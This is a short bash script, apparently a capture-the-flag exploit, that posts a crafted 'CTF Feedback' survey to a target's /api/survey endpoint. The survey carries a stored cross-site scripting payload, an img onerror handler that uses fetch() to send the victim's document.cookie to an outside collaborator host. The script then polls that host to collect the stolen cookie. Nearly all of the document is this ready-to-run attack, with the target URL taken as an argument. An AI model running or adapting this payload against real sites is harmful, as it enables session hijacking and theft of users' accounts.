#!/usr/bin/env nix-shell
#! nix-shell -I nixpkgs=https://github.com/NixOS/nixpkgs/archive/c23193b943c6c689d70ee98ce3128239ed9e32d1.tar.gz -i bash -p bash -p curl -p websocat -p cacert
set -euo pipefail

nonce="$RANDOM-$RANDOM"

surveyjson='{"title": "CTF Feedback", "pages": [{"name": "page1", "elements": [{"type": "html", "name": "question2", "html": "{question1} hi"}, {"type": "text", "name": "question1", "defaultValue": "<img src=x onerror=fetch('\'https://collaborator.memes.nz/put/$nonce/\''+document.cookie) />"}]}], "headerView": "advanced"}'

curl -H POST $1/api/survey --data-urlencode "survey=$surveyjson"
echo

curl -m 10 -v https://collaborator.memes.nz/get/$nonce
